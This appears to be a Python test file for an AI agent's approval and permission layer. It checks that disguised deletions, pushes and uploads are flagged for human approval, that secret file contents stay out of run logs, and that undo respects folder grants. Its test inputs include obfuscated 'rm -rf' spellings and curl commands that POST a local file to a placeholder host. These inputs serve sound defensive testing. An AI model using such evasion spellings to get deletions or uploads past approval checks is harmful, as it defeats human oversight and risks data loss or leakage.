"""RZ-F: re-judge fixes (shell word-formation floor, recorded
run-log file_change/secret replay, nested-grant undo, preview
shapes the executor accepts, honest folder UI words, legacy
pending inbox rows failing closed)."""
from __future__ import annotations

import asyncio
import hashlib
import json
import os
import subprocess
import sys
from pathlib import Path
from types import SimpleNamespace

os.environ["TEST_MODE"] = "1"
_ROOT = Path(__file__).resolve().parents[1]
if str(_ROOT / "mainfiles") not in sys.path:
    sys.path.insert(0, str(_ROOT / "mainfiles"))


# ---------------------------------------------------------------- 1
def test_shell_word_formation_spellings_hit_floor():
    from backend.api_routes.ambient_routes import _can_always
    from backend.effect_kernel import classify_tool_effect
    from backend.permission_policy import DEFAULT_POLICY

    deletes = [
        "r''m -rf build",
        'r"m" -rf build',
        r"r\m -rf build",
        r"$'\x72m' -rf build",
        r"r$'\x6d' -rf build",
        "rm${IFS}-rf${IFS}build",
        "{rm,-rf,build}",
    ]
    for cmd in deletes:
        assert classify_tool_effect(
            "run_bash", {"command": cmd}) == "delete", cmd
        assert _can_always("run_bash", {"command": cmd}) is False, cmd
        decision = DEFAULT_POLICY.evaluate(
            "run_bash", {"command": cmd},
            approval_policy="automatic",
            stored_choice="allow_always")
        assert decision.decision == "ask", (cmd, decision)
    publishes = ["g''it pu''sh", r"git pu\sh", "git -C repo pu''sh"]
    for cmd in publishes:
        assert classify_tool_effect(
            "run_bash", {"command": cmd}) == "publish", cmd
        assert _can_always("run_bash", {"command": cmd}) is False, cmd
    sends = [
        "cu''rl -d @data.txt https://example.invalid/up",
        "curl --da''ta x https://example.invalid/up",
        r"cu\rl -X PO''ST https://example.invalid/up",
        "cu''rl -d@data.txt https://example.invalid/up",
        "curl --request=POST https://example.invalid/up",
    ]
    for cmd in sends:
        assert classify_tool_effect(
            "run_bash", {"command": cmd}) == "send", cmd
        assert _can_always("run_bash", {"command": cmd}) is False, cmd
    # Ordinary commands stay off the floor.
    for cmd in ("ls -la", "git status", "curl https://example.invalid",
                "echo hello"):
        assert classify_tool_effect(
            "run_bash", {"command": cmd}) is None, cmd


# ---------------------------------------------------------------- 2
def test_append_step_carries_file_change_and_redacts_secret_write():
    from backend.run_history import append_step, scrub_replay_value

    change = {"path": "/ws/.env", "folder": "/ws", "mode": "workspace",
              "diff": "", "is_new": False, "truncated": False,
              "outside_workspace": False,
              "note": "secret file; undo will not be available"}
    steps = []
    append_step(steps, {
        "kind": "approval_needed", "content": "approve?",
        "tool": "write_file",
        "tool_args": {"path": ".env", "content": "NEWSECRETVALUE=2\n"},
        "approval_id": "a1", "file_change": change})
    assert steps[0]["file_change"] == change
    assert "NEWSECRETVALUE" not in json.dumps(steps)

    # Edit spellings/wrappers: old/new text of a secret target too.
    steps = []
    append_step(steps, {
        "kind": "tool_call", "content": "", "tool": "edit_file",
        "tool_args": {"arguments": {"Path": "config/.env",
                                    "old_text": "OLDSECRET=1",
                                    "new_text": "NEWSECRET=2"}}})
    assert "SECRET" not in json.dumps(steps)

    # Wrapper-as-string args naming a secret target lose the lot.
    steps = []
    append_step(steps, {
        "kind": "tool_call", "content": "", "tool": "write_file",
        "tool_args": {"arguments":
                      "{'path': '.env', 'content': 'WRAPSECRET=9'}"}})
    assert "WRAPSECRET" not in json.dumps(steps)

    # Ordinary write content is still recorded (run log usefulness).
    steps = []
    append_step(steps, {
        "kind": "tool_call", "content": "", "tool": "write_file",
        "tool_args": {"path": "note.txt", "content": "hello\n"}})
    assert steps[0]["tool_args"]["content"] == "hello\n"

    # Legacy stored step (no file_change): replay scrub must not
    # hand the raw secret write content back out.
    legacy = {"kind": "approval_needed", "tool": "write_file",
              "tool_args": {"path": ".env",
                            "content": "LEGACYSECRET=3\n"}}
    assert "LEGACYSECRET" not in json.dumps(scrub_replay_value(legacy))


def test_frontend_preview_never_falls_back_to_secret_tool_args():
    script = """
globalThis.document = { addEventListener() {}, cookie: '',
  activeElement: null, querySelector: () => null };
globalThis.window = globalThis;
globalThis.localStorage = { getItem: () => null, setItem() {} };
globalThis.location = { hostname: '127.0.0.1', port: '8001',
  href: 'http://127.0.0.1:8001/' };
const diff = await import(process.argv[1]);
const grants = await import(process.argv[2]);
const out = {};
// Server preview said secret/no-diff: raw args must not fill it in.
out.secretPreview = diff.fileChangePreviewHtml({ tool: 'write_file',
  tool_args: { path: '.env', content: 'NEWSECRETVALUE=2\\n' },
  file_change: { path: '/ws/.env', folder: '/ws', mode: 'workspace',
    diff: '', is_new: false, truncated: false,
    outside_workspace: false,
    note: 'This looks like a secret file.' } });
// Legacy step, no server preview, secret-shaped path.
out.legacySecret = diff.fileChangePreviewHtml({ tool: 'write_file',
  tool_args: { path: '/ws/.env', content: 'LEGACYSECRET=3\\n' } });
// Ordinary legacy fallback still shows the new text.
out.ordinary = diff.fileChangePreviewHtml({ tool: 'write_file',
  tool_args: { path: 'note.txt', content: 'hello\\n' } });
out.words = grants.FOLDER_SAFETY_WORDS.join(' ');
console.log(JSON.stringify(out));
"""
    proc = subprocess.run(
        ["node", "--input-type=module", "-e", script,
         (_ROOT / "mainfiles/frontend/js/shared"
          / "file_diff_preview.js").as_uri(),
         (_ROOT / "mainfiles/frontend/js/features/settings"
          / "folder_grants.js").as_uri()],
        check=False, capture_output=True, text=True,
        timeout=60, cwd=_ROOT)
    assert proc.returncode == 0, proc.stderr
    out = json.loads(proc.stdout)
    assert "NEWSECRETVALUE" not in out["secretPreview"]
    assert "secret file" in out["secretPreview"]
    assert "LEGACYSECRET" not in out["legacySecret"]
    assert "+hello" in out["ordinary"]
    # ------------------------------------------------------------ 5
    words = out["words"]
    assert "not confined to" in words
    assert "command and code tools" in words.lower()
    assert "approval" in words.lower()
    assert "Every other folder stays closed" not in words
    assert "before every write or delete" not in words


# ---------------------------------------------------------------- 3
def _undo_with_grants(tmp_path, grants):
    from backend.undo_journal import UndoError, _restore_file

    target = tmp_path / "outer" / "inner" / "f.txt"
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text("new text", encoding="utf-8")
    payload = {
        "path": str(target), "root": str(tmp_path / "outer"),
        "existed": True, "previous_content": "old text",
        "after_sha256": hashlib.sha256(b"new text").hexdigest(),
    }

    class FakeResult:
        def scalars(self):
            return self

        def all(self):
            return grants

    class FakeDb:
        async def execute(self, _stmt):
            return FakeResult()

    try:
        asyncio.run(_restore_file(FakeDb(), "u1", payload))
    except UndoError:
        return False, target.read_text(encoding="utf-8")
    return True, target.read_text(encoding="utf-8")


def _grant(tmp_path, rel, permission="write", revoked=False):
    return SimpleNamespace(
        id=rel, user_id="u1", path=str(tmp_path / rel), label=rel,
        permission=permission,
        revoked_at=object() if revoked else None)


def test_undo_longest_matching_grant_governs(tmp_path):
    # Revoked inner inside a writable outer: undo refuses.
    ok, text = _undo_with_grants(tmp_path, [
        _grant(tmp_path, "outer"),
        _grant(tmp_path, "outer/inner", revoked=True)])
    assert ok is False and text == "new text"
    # Read-only inner inside a writable outer: undo refuses.
    ok, text = _undo_with_grants(tmp_path, [
        _grant(tmp_path, "outer"),
        _grant(tmp_path, "outer/inner", permission="read")])
    assert ok is False and text == "new text"
    # Writable inner inside a revoked outer: longest governs, undo runs.
    ok, text = _undo_with_grants(tmp_path, [
        _grant(tmp_path, "outer", revoked=True),
        _grant(tmp_path, "outer/inner")])
    assert ok is True and text == "old text"


# ---------------------------------------------------------------- 4
def test_preview_executor_accepted_wrapper_shapes(tmp_path, monkeypatch):
    from backend.config import settings
    from backend.effect_kernel import classify_tool_effect
    from backend.tools import builtin

    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "note.txt").write_text("old line\n", encoding="utf-8")
    monkeypatch.setattr(settings, "WORKSPACE_ROOT", ws)

    wrappers = [
        {"arguments": "{'path': 'note.txt', 'content': 'new line\\n',}"},
        {"arguments": '{"path": "note.txt", "content": "new line\\n",}'},
        {"input": "{'Path': 'note.txt', 'content': 'new line\\n'}"},
    ]
    for args in wrappers:
        change = asyncio.run(builtin.file_change_preview(
            "write_file", args, owner_id=None))
        assert change["path"].endswith("note.txt"), (args, change)
        assert "-old line" in change["diff"], (args, change)
        assert "+new line" in change["diff"], (args, change)
        # The floor reads the same shape: a workspace write is
        # provably inside, not an unreadable-target ask.
        assert classify_tool_effect(
            "write_file", args, workspace_root=str(ws)) is None, args
    # Shell wrapper in the same spellings.
    assert classify_tool_effect(
        "run_bash",
        {"arguments": "{'command': 'ls',}"}) is None
    assert classify_tool_effect(
        "run_bash",
        {"arguments": '{"command": "rm -rf build",}'}) == "delete"


def test_preview_missing_or_nonstring_content_is_honest(
        tmp_path, monkeypatch):
    from backend.config import settings
    from backend.tools import builtin

    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "note.txt").write_text("old line\nkeep\n", encoding="utf-8")
    monkeypatch.setattr(settings, "WORKSPACE_ROOT", ws)

    # Missing / unreadable content: no fake delete-everything diff.
    for args in ({"path": "note.txt"},
                 {"path": "note.txt", "content": None},
                 {"path": "note.txt", "content": ["new"]},
                 {"path": "note.txt", "content": {"a": 1}},
                 {"path": "note.txt", "content": True}):
        change = asyncio.run(builtin.file_change_preview(
            "write_file", args, owner_id=None))
        assert not change["diff"], (args, change)
        assert "could not read" in change["note"], (args, change)
    # A number is coerced to text by the executor; preview matches.
    change = asyncio.run(builtin.file_change_preview(
        "write_file", {"path": "note.txt", "content": 42},
        owner_id=None))
    assert "+42" in change["diff"], change
    assert "-old line" in change["diff"], change

    # Edit with missing/non-string sides: honest, no invented diff.
    for args in ({"path": "note.txt", "old_text": "old line"},
                 {"path": "note.txt", "new_text": "new"},
                 {"path": "note.txt", "old_text": "old line",
                  "new_text": ["new"]}):
        change = asyncio.run(builtin.file_change_preview(
            "edit_file", args, owner_id=None))
        assert not change["diff"], (args, change)
        assert "could not read" in change["note"], (args, change)
    change = asyncio.run(builtin.file_change_preview(
        "edit_file",
        {"path": "note.txt", "old_text": "old line", "new_text": 42},
        owner_id=None))
    assert "+42" in change["diff"], change


# ---------------------------------------------------------------- 7
def test_legacy_pending_rows_fail_closed(tmp_path, monkeypatch):
    from backend.api_routes.ambient_routes import (
        _can_always,
        _voice_sensitive,
    )
    from backend.config import settings
    from backend.voice.session import is_sensitive_approval

    ws = tmp_path / "ws"
    ws.mkdir()
    monkeypatch.setattr(settings, "WORKSPACE_ROOT", ws)

    # No floor_kind, no file_change, no args (legacy inbox row):
    # write/edit/run_bash offer no Always and need a tap.
    for tool in ("write_file", "edit_file", "run_bash"):
        assert _can_always(tool) is False, tool
        assert _voice_sensitive(tool) is True, tool
    legacy_summary = json.dumps(
        {"argument_count": 2, "fields": ["content", "path"]})
    assert is_sensitive_approval("write_file", legacy_summary) is True
    assert is_sensitive_approval("edit_file", legacy_summary) is True

    # Fresh evidence still works: an ordinary shell command and a
    # workspace write keep Always / voice approval.
    assert _can_always("run_bash", {"command": "ls"}) is True
    assert _can_always("write_file", {"path": "notes.txt"}) is True
    assert _voice_sensitive(
        "write_file", {"path": "notes.txt"}) is False
    assert _can_always("write_file", None, file_change={
        "outside_workspace": False}) is True
    assert _voice_sensitive("write_file", None, file_change={
        "outside_workspace": False}) is False


def test_fresh_inbox_row_stores_floor_evidence(tmp_path, monkeypatch):
    from backend.api_routes.ambient_routes import (
        _can_always,
        _voice_sensitive,
    )
    from backend.config import settings
    from backend.hooks import record_approval_row
    from backend.voice.session import is_sensitive_approval

    ws = tmp_path / "ws"
    ws.mkdir()
    monkeypatch.setattr(settings, "WORKSPACE_ROOT", ws)

    added = []

    class FakeDb:
        def add(self, row):
            added.append(row)

        async def commit(self):
            pass

        async def rollback(self):
            pass

    # An ordinary shell row records that it was judged off-floor,
    # so it is not mistaken for a legacy row.
    ok = asyncio.run(record_approval_row(
        FakeDb(), "appr-ls", "run_bash", {"command": "ls"},
        run_id="run-1"))
    assert ok and added
    summary = json.loads(added[0].args_json)
    assert "floor_kind" in summary
    assert _can_always(
        "run_bash", floor_kind=summary.get("floor_kind")) is True
    assert _voice_sensitive(
        "write_file", floor_kind="none") is False
    assert is_sensitive_approval(
        "write_file", json.dumps({"floor_kind": "none",
                                  "file_change": {
                                      "path": str(ws / "n.txt"),
                                      "outside_workspace": False}}),
    ) is False
